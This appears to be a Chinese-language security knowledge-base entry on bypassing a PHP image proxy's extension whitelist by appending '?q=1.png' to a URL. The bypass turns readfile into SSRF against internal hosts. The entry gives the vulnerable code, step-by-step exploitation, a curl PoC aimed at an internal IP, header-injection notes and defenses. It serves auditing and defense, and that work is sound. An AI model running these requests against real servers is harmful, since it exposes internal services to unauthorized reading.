---
id: web-generic-ssrf-php-readfile-explode-extension-whitelist-query-suffix-bypass
title: PHP readfile 图片代理的 explode('.') 末段白名单绕过：把 .png 放进查询串末尾即通过扩展名检查并 SSRF 任意目标
type: scenario
domain: web
path: web/generic/ssrf
technique: php-readfile-explode-last-segment-extension-whitelist-query-suffix-bypass
tags:
- web
- ssrf
- php
- readfile
- extension-whitelist
- whitelist-bypass
- base64
- code-audit
- query-suffix
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1511
  verified_at: '2026-12-22T07:00:34+08:00'
  notes: 已对照原文核对 pic.php 校验链（url base64 解码、strtolower/trim、explode 末段 jpg/gif/png/jpeg 白名单、strstr 禁 php 与 chr(0)、strlen>256、header Content-Type image/{type} 加 readfile）及查询串补 .png 绕过（/?q=1.png、/?1.png）与原文一致；已修正 %00 路径被误述为 chr(0) 拦截的细节（解码后仍含 php，先中 php 分支）；产品名已匿名化；affected_versions 未设（下载包版本仅分析对象）；dedup 与既有 SSRF 卡为 related 非同链，CRLF 草稿按同 sink 合并合理；PoC 未实跑。
url: /docs/web/generic/ssrf/web-generic-ssrf-php-readfile-explode-extension-whitelist-query-suffix-bypass/
draft: false
kb_aliases:
- 图片代理 SSRF
- base64 url 参数 SSRF
- explode 扩展名白名单绕过
- 查询串 .png 后缀绕过
- readfile SSRF
- /?1.png 绕过扩展名校验
---

## 一句话结论

当 PHP 图片代理 `pic.php` 先把 `url` 参数 base64 解码，再用 `explode('.', $url)` 取最后一段作为"扩展名"并要求属于 `jpg/gif/png/jpeg`（同时用 `strstr` 禁掉 `php` 与 NUL、限制长度），最后 `readfile($url)` 时，只要让 URL 字符串以 `.png` 这类片段结尾即可通过检查——把 `.png` 塞进查询串（如 `http://target/search/?q=1.png`，或 `http://target/?1.png`）时目标资源不是图片也能通过，服务端随即请求该 HTTP URL 形成 SSRF，读取任意内网 HTTP 响应。

## 原理

- **入口与校验顺序**：`url`（base64 编码）与 `type` 均来自 GET；`$img_url = strtolower(trim(base64_decode($_GET['url'])))`、`$_GET['type'] = strtolower(trim($_GET['type']))`。依次检查：
  1. `explode('.', $img_url)` 后元素数需 > 1，取 `$urls[count($urls)-1]` 作为 `$file_type`，必须在 `array('jpg','gif','png','jpeg')` 中；
  2. `strstr($img_url, 'php')` 为真则拒绝（转小写后匹配，大小写不绕）；
  3. `strstr($img_url, chr(0))` 为真则拒绝（NUL 截断）；
  4. `strlen($img_url) > 256` 拒绝；
  5. `header("Content-Type: image/{$_GET['type']}")` 后 `readfile($img_url)`。
- **检查对象是 URL 字符串而非实际资源**：第 1 步只看最后一个 `.` 之后的内容，只要 URL 的"最后一段"落在白名单里就通过；目标真实返回什么内容、URL 指向什么路径都不受限制。NUL 检查只挡 `%00` 截断，拦不住"在 URL 合法位置追加后缀"。
- **查询串承载后缀**：HTTP URL 的查询串（`?` 之后）可携带任意字符。把 `?q=1.png` 或 `?1.png` 拼到目标 URL 末尾后，`explode('.')` 的最后一段是 `1.png` → `$file_type = 'png'` 通过白名单；`php`/NUL/长度检查也满足；而 `readfile('[http://target/...?q=1.png')` 请求的是目标主机对应路径，尾部的 `q=1.png` 只是无害的查询参数（对不带该参数的页面会被忽略），目标资源不需要真的是图片。
- **为什么用 `/?1.png` 也行**：`http://host/?1.png` 等价于给首页带一个无键值查询参数，页面通常会忽略，但字符串以 `.png` 结尾同样通过 `explode('.')` 末段检查。
- **SSRF 成立条件**：`readfile()` 访问 URL 需要 `allow_url_fopen=On`（PHP 默认开启），此时 `readfile` 会用 HTTP 流请求任意 `http(s)://` 地址并把响应体直接输出。
- **原文尝试过但走不通的路径**（反向排除）：`http://x/1.php` 与 `http://x/1.php%00.png` 解码后均含 `php` 子串，被 `strstr($img_url,'php')` 拦（`%00` 只是字面三字符、`base64_decode` 不会把它变成 NUL 字节，故先命中 `php` 分支）；真正含 NUL 字节的字符串由 `strstr($img_url, chr(0))` 拦；`len>256` 的长 payload 被长度限制拦；`type` 与 URL 后缀不一致时只影响 Content-Type，不影响 `readfile` 是否执行。
- **回显问题**：响应头是 `Content-Type: image/{type}`，浏览器拿到 HTML 等非图片内容时往往按图片解码/下载而不是直接显示；原文改用 `type` 参数注入换行（`type=png%0A%0Dtest`）或换浏览器/查看原始文件流来读出响应内容。

## 触发条件

- PHP 应用存在读取远程 URL 的功能（如 `readfile`/`file_get_contents`/`curl` 的图片代理），且 `url` 参数经 base64 编码传入（原文写法）。
- 扩展名校验形如 `explode('.', $url)` 取最后一段并只做白名单 `in_array`，且不解析/锁定目标主机与路径。
- 存在 `strstr($url,'php')` 之类黑名单时的限制：目标 URL 字符串（转小写后）不得包含 `php`、不得含 NUL、长度不得超过 256；因此该技巧适合打内网中路径不含 `php` 子串的端点（伪静态路由、带参数入口、静态/接口路径等）。
- PHP `allow_url_fopen=On`，目标主机可从服务器出网到达。

## 利用步骤

1. 构造目标 URL，在其末尾追加查询串让最后一个 `.` 之后为白名单后缀：`http://<host>/<path>?q=1.png` 或 `http://<host>/?1.png`。
2. 确认整串不含 `php`（不区分大小写）、不含 NUL、长度 ≤ 256。
3. 对 URL 做 base64 编码得到 `url` 参数值（若 base64 含 `+`，作为查询参数提交时须 URL 编码为 `%2B`）。
4. 请求 `GET /pic.php?url=<base64>&type=png`。
5. 服务端 `readfile` 请求目标地址并把响应体回显——若响应以 `Content-Type: image/png` 导致浏览器不显示，可换看原始响应/抓包，或利用 `type` 参数让 Content-Type 失效/注入头（见变体与关联）后再用浏览器查看。

## PoC

```bash
# 目标 URL 结尾用查询串补 .png，避开 explode('.') 末段白名单与 'php' 子串黑名单
TARGET='http://10.0.0.5:8080/internal/api?q=1.png'      # 不含 php，长度 <=256
B64=$(printf '%s' "$TARGET" | base64 -w0 | sed 's/+/%2B/g')  # base64 里的 + 需转义
curl -i "http://target/app/pic.php?url=${B64}&type=png"
```

```php
// 对应的脆弱校验逻辑（原文）
$img_url = strtolower(trim(base64_decode($_GET['url'])));
$urls = explode('.', $img_url);
if (count($urls) <= 1) die('image type forbidden 0');
$file_type = $urls[count($urls) - 1];
if (!in_array($file_type, array('jpg','gif','png','jpeg'))) die('image type foridden 1');
if (strstr($img_url, 'php')) die('image type forbidden 2');
if (strstr($img_url, chr(0))) die('image type forbidden 3');
if (strlen($img_url) > 256) die('url too length forbidden 4');
header("Content-Type: image/{$_GET['type']}");
readfile($img_url);   // 此处发出 SSRF 请求
```

## 变体与关联

- **同思路变体**：`?x.png`、`?q=1.png`、`/?1.png`、路径中直接以 `.png` 结尾（如伪静态页面 `/a/b.png`）；若校验改成 `end(explode(...))`、`substr` 取最后点或 `pathinfo` 等同理会受"查询串/片段补后缀"影响；若校验 `strstr('php')` 前有 `urldecode` 则可用 `%70hp` 等编码绕过（本原文未给出该绕过）。
- [[web-generic-ssrf-curl-pathinfo-extension-windows-fragment-query-bypass]]：同样是"给 URL 追加 ?.jpg 让后缀检查通过"，但那是 Windows libcurl 对 `file://` 忽略 query/fragment 读本地文件（pathinfo 校验 + curl_exec）；本卡是 `explode('.')` 末段白名单 + HTTP 查询串 + `readfile` SSRF。
- [[web-generic-ssrf-poscms-downfile-dr-catcher-data-file-protocol-extension-bypass]]：同样是 PHP CMS 的 URL 扩展名校验绕过，但用 `url#.` 让 `strrchr` 取到空扩展名（file:// 任意文件读）；机制与落点不同。
- [[web-generic-ssrf-java-file-url-fragment-suffix-avatar-read]]、[[web-generic-ssrf-libcurl-file-scheme-query-drop-vs-file-get-contents]]：同属"后缀白名单 vs 运行时解析不一致"一族（Java fragment / libcurl file 协议丢弃 query）。
- **回显相关变体**：响应头 `Content-Type: image/{$_GET['type']}` 的 `type` 参数可控且 `header()` 直接拼接——可作为 CRLF/响应头注入入口（原文用 `type=png%0A%0Dtest` 尝试让浏览器把内容当文本显示；PHP 较新版本 `header()` 拒绝换行，该位置更常见的后果是头未生效、按默认 text/html 渲染出 SSRF 内容）。参见 [[web-generic-crlf-php-header-location-response-splitting]]。
- **边界**：`readfile` 需 `allow_url_fopen=On`；`php` 子串与 256 长度限制会挡住部分目标；若后端对 URL 做了 host 白名单或协议限制，本技巧不适用（本文只讨论扩展名检查）。

## 检测与防御

- **修复校验**：不要只检查 URL 字符串的"扩展名"；改用 `parse_url` 解析并锁定 scheme/host/port/IP（解析后校验 DNS 结果，禁止内网与回环），或只允许访问白名单域名；从本地文件表/对象存储读取而非任意 URL。
- **禁用危险函数/协议**：`readfile` 等支持 URL 的函数关闭 `allow_url_fopen`（或分离代理进程、禁止出网），必要时用 `curl` 并限制协议（`CURLOPT_PROTOCOLS` 仅 HTTP/HTTPS，禁 `file://`）。
- **输入校验**：对 `url` 解码后做严格白名单（如 `^https://cdn\.example\.com/[a-zA-Z0-9/_-]+\.(jpg|png)$`），拒绝 `?`/`#`/多余参数；`type` 不要直接拼进 `header()`，改为固定枚举映射。
- **检测信号**：`url` 参数（base64 解码后）以 `.png` 等后缀结尾但实际为查询串参数；服务端对非常规主机/端口的出站 HTTP 请求；`readfile`/`file_get_contents` 访问用户可控 URL 的代码审计告警。
